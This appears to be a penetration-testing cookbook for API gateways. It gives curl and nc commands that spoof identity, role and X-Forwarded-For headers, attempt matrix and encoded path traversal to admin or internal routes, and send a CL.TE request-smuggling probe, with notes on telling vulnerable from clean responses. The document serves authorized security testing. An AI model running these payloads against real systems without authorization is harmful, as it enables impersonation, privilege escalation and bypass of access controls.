# Microservices & API Gateway Security Cookbook

Concrete recipes for identity header spoofing, proxy path traversal, IP spoofing, and request smuggling detection.
Substitute real in-scope values for `<url>`, `<host>`, and tokens.

---

## 1. Internal Identity Header Spoofing

### Test: Client-injected internal headers
```bash
# Spoof user ID header
curl -sS -w '\n%{http_code}' --max-time 15 '<url>/api/v1/user/profile' \
  -H 'Authorization: Bearer <USER_A_TOKEN>' \
  -H 'X-User-Id: user-b-id'

# Spoof internal role header
curl -sS -w '\n%{http_code}' --max-time 15 '<url>/api/v1/user/profile' \
  -H 'Authorization: Bearer <USER_A_TOKEN>' \
  -H 'X-Roles: admin,superuser' \
  -H 'X-User-Group: administrators'
```

### Analysis
- Response returns User B's profile or grants admin privileges -> **Internal Identity Header Spoofing (Critical)**.
- Gateway strips injected headers and returns User A's profile -> Clean.

---

## 2. Gateway Route Leakage / Matrix Path Traversal

### Test: Matrix parameter & encoding traversal
```bash
curl -sS -w '\n%{http_code}' --max-time 10 '<url>/api/v1/public/..;/admin'
curl -sS -w '\n%{http_code}' --max-time 10 '<url>/api/v1/public/..;/internal/health'
curl -sS -w '\n%{http_code}' --max-time 10 '<url>/api/v1/public/%2e%2e/internal'
```

### Analysis
- `200 OK` returning internal microservice endpoints or health/metrics data -> **Gateway Route Leakage / Path Traversal (High/Critical)**.
- `404 Not Found` / `403 Forbidden` -> Clean.

---

## 3. IP Spoofing via Forwarded Headers

### Test: Client-supplied X-Forwarded-For
```bash
curl -sS -w '\n%{http_code}' --max-time 10 '<url>/api/v1/admin' \
  -H 'X-Forwarded-For: 127.0.0.1' \
  -H 'X-Real-IP: 127.0.0.1' \
  -H 'X-Client-IP: 127.0.0.1'
```

### Analysis
- `200 OK` on an IP-restricted admin endpoint -> **IP Spoofing via Forwarded Header (High)**.
- `403 Forbidden` -> Gateway overwrites or ignores client `X-Forwarded-For` -> Clean.

---

## 4. HTTP Request Smuggling Probe (CL.TE Differential)

### Non-destructive CL.TE differential timing probe
```bash
printf "POST / HTTP/1.1\r\nHost: <host>\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG" | nc -w 10 <host> 80
```

### Analysis
- Server response hangs/times out -> Potential CL.TE desynchronization (Medium/High).
- Immediate response -> Clean.
